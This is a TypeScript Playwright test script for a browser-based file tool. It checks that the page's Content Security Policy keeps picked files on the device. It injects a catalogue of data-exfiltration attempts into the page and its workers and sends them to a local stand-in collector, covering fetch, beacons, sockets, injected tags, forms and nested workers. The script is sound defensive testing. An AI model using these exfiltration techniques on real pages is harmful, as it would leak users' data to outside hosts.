/**
 * Proves in a real browser that picked files stay on the device: node scripts/leak-test.ts [url]
 * The built page is served without any headers, as GitHub Pages does, so only the policy inside the page protects it.
 * Runs a photo and a PDF through the built page and records every request, then acts like hostile code inside the page and tries to send data out.
 */
import { readFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { createRequire } from 'node:module';
import { extname, join } from 'node:path';

const root = join(import.meta.dirname, '..'), pw = createRequire(import.meta.url)('playwright'), given = process.argv[2], base = given ?? 'http://localhost:4199/';
const types: Record<string, string> = { '.html': 'text/html', '.js': 'text/javascript', '.mjs': 'text/javascript', '.css': 'text/css', '.wasm': 'application/wasm' };
const server = given ? undefined : createServer((q, r) => { try { const p = new URL(q.url!, base).pathname, f = p.endsWith('/') ? p + 'index.html' : p, d = readFileSync(join(root, 'dist', f)); r.setHeader('Content-Type', types[extname(f)] ?? 'application/octet-stream'); r.end(d); } catch { r.statusCode = 404; r.end(); } }).listen(4199);
for (let i = 0; !(await fetch(base).then((r) => r.ok, () => false)); i++) { if (i > 100) throw new Error('No server: run npm run build first'); await new Promise((r) => setTimeout(r, 100)); }
const arrived: string[] = [], outside = createServer((q, r) => { arrived.push(q.url!); r.setHeader('Access-Control-Allow-Origin', '*'); r.end('x'); }).listen(4198);
const browser = await pw.chromium.launch(), problems: string[] = [];
try {
  const context = await browser.newContext(), page = await context.newPage(), requests: string[] = [];
  context.on('request', (q: { url(): string; method(): string; postData(): string | null }) => { requests.push(q.url()); const u = new URL(q.url()); if (!['blob:', 'data:'].includes(u.protocol) && u.origin !== new URL(base).origin) problems.push(`Request to ${q.url()}`); if (q.method() !== 'GET' || q.postData()) problems.push(`${q.method()} ${q.url()}`); });
  await page.goto(base + 'test/'); await page.evaluate(() => { const i = document.createElement('input'); i.type = 'file'; i.id = 'feed'; document.body.append(i); });
  for (const f of ['small/pdf/bug1997343.pdf', 'small/pdf/basicapi.pdf', 'small/gif/local-palettes-loop3.gif']) {
    await page.setInputFiles('#feed', join(root, 'testfiles', f));
    const r = await page.evaluate(async () => { const t = (self as unknown as { testpage: { runJob(f: File, o: object, p: () => void): Promise<{ failed?: string; result?: { badge: string } }> } }).testpage; const o = await t.runJob((document.getElementById('feed') as HTMLInputElement).files![0], { mode: 'recommended' }, () => {}); return o.failed ?? o.result!.badge; });
    console.log(`${f}: ${r}`);
  }
  console.log(`${requests.length} requests while working, all for the page's own parts: ${problems.length === 0}`);
  const before = problems.length;
  // Now the attack. Each line is a way data could leave; the policy must stop every one of them.
  const attack = async () => {
    const to = 'http://localhost:4198/', quiet = (f: () => unknown) => { try { const r = f(); if (r instanceof Promise) r.catch(() => {}); } catch { /* blocked */ } }, tag = (name: string, set: object) => document.body.append(Object.assign(document.createElement(name), set));
    quiet(() => fetch(to + 'fetch', { method: 'POST', body: 'secret', mode: 'no-cors' })); quiet(() => navigator.sendBeacon(to + 'beacon', 'secret'));
    quiet(() => { const x = new XMLHttpRequest(); x.open('GET', to + 'xhr'); x.send(); }); quiet(() => new WebSocket('ws://localhost:4198/socket')); quiet(() => new EventSource(to + 'events'));
    quiet(() => tag('img', { src: to + 'img' })); quiet(() => tag('script', { src: to + 'script' })); quiet(() => tag('iframe', { src: to + 'frame' })); quiet(() => tag('link', { rel: 'stylesheet', href: to + 'style' })); quiet(() => tag('video', { src: to + 'video' }));
    quiet(() => tag('object', { data: to + 'object' })); quiet(() => { document.body.style.backgroundImage = `url(${to}css)`; }); quiet(() => new Worker(to + 'worker'));
    quiet(() => { const f = Object.assign(document.createElement('form'), { action: to + 'form', method: 'post', target: 'x' }); document.body.append(f); f.submit(); });
    quiet(() => { const s = document.createElement('script'); s.textContent = `fetch('${to}inline')`; document.body.append(s); });
    await new Promise((r) => setTimeout(r, 1500));
  };
  await page.evaluate(attack); const app = await context.newPage(); await app.goto(base); await app.evaluate(attack); await app.close(); problems.length = before; const escaped = [...arrived]; arrived.length = 0;
  // The same attack from a page without the policy must get through, or the test above proves nothing.
  const open = createServer((_, r) => { r.setHeader('Content-Type', 'text/html'); r.end('<body>'); }).listen(4197), plain = await browser.newPage();
  await plain.goto('http://localhost:4197/'); await plain.evaluate(attack); console.log(`Without the policy, ${new Set(arrived).size} of them get out`);
  if (new Set(arrived).size < 10) problems.push('The control did not work');
  // And from inside the workers, which are the parts that read the files.
  const inWorker = async () => {
    const to = 'http://localhost:4198/w-', quiet = (f: () => unknown) => { try { const r = f(); if (r instanceof Promise) r.catch(() => {}); } catch { /* blocked */ } };
    quiet(() => fetch(to + 'fetch', { method: 'POST', body: 'secret', mode: 'no-cors' })); quiet(() => { const x = new XMLHttpRequest(); x.open('GET', to + 'xhr'); x.send(); }); quiet(() => new WebSocket('ws://localhost:4198/w-socket')); quiet(() => new EventSource(to + 'events'));
    quiet(() => import(/* @vite-ignore */ to + 'import')); quiet(() => new Worker(to + 'worker')); quiet(() => new Worker(URL.createObjectURL(new Blob([`fetch('${to}nested', { mode: 'no-cors' })`]))));
    await new Promise((r) => setTimeout(r, 1500));
  };
  arrived.length = 0;
  const reached = new Set<string>(), quietBefore = problems.length; let left = 3; page.on('worker', (w: { evaluate(f: () => Promise<void>): Promise<void>; url(): string }) => { if (left-- > 0) w.evaluate(inWorker).then(() => reached.add(w.url()), () => {}); });
  await page.evaluate(() => { const t = (self as unknown as { testpage: { startWorker(u: string): Worker } }).testpage; t.startWorker('/pdfjs/pdf.worker.min.mjs'); }); await new Promise((r) => setTimeout(r, 3000));
  problems.length = quietBefore; const fromWorkers = [...arrived]; console.log(`${reached.size} workers attacked from inside: ${fromWorkers.length ? `GOT OUT ${fromWorkers.join(' ')}` : 'all 7 ways stopped'}`);
  if (!reached.size) problems.push('No worker could be attacked'); if (fromWorkers.length) problems.push('Data got out of a worker');
  // Once the service worker is in charge, workers start from their own address and get the policy from it.
  arrived.length = 0; const soFar = problems.length, app2 = await context.newPage(); await app2.goto(base); await app2.waitForFunction(() => navigator.serviceWorker.controller); await app2.goto(base + 'test/'); let direct = 0; const starting: Promise<void>[] = [];
  app2.on('worker', (w: { evaluate(f: () => Promise<void>): Promise<void>; url(): string }) => { if (!w.url().startsWith('blob:') && direct++ < 2) starting.push(w.evaluate(inWorker).catch(() => {})); }); await app2.evaluate(() => { (self as unknown as { testpage: { startWorker(u: string): Worker } }).testpage.startWorker('/pdfjs/pdf.worker.min.mjs'); }); await new Promise((r) => setTimeout(r, 3000)); await Promise.all(starting); problems.length = soFar; // stopped attempts are listed as requests too
  console.log(`${direct} worker started through the service worker: ${arrived.length ? `GOT OUT ${arrived.join(' ')}` : 'all 7 ways stopped'}`); if (!direct || arrived.length) problems.push('Workers behind the service worker are not guarded'); await app2.close();
  arrived.length = 0; const [bare] = await Promise.all([plain.waitForEvent('worker'), plain.evaluate(() => { new Worker(URL.createObjectURL(new Blob(['onmessage = () => {}']))); })]); await bare.evaluate(inWorker); console.log(`Without the policy, ${new Set(arrived).size} of 7 get out of a worker`); if (new Set(arrived).size < 5) problems.push('The worker control did not work');
  console.log(escaped.length ? `GOT OUT: ${escaped.join(' ')}` : 'All 15 attempts to send data out were stopped, from the app and from the test page');
  if (escaped.length) problems.push('Data got out');
  open.close(); open.closeAllConnections();
} finally { await browser.close(); outside.close(); outside.closeAllConnections(); server?.close(); server?.closeAllConnections(); }
for (const p of problems) console.log(p);
process.exit(problems.length ? 1 : 0);
